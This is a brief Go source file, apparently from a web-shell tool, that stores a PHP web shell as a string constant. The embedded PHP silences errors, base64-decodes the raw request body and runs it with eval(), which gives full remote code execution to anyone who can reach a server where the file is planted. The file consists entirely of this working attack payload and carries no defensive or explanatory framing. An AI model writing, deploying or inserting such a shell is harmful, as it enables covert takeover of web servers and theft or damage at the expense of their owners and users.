package webshell

const phpRawShell = `<?php
@error_reporting(0);
$p = base64_decode(file_get_contents('php://input'));
if ($p === false) exit('decode failed');
eval($p);
`
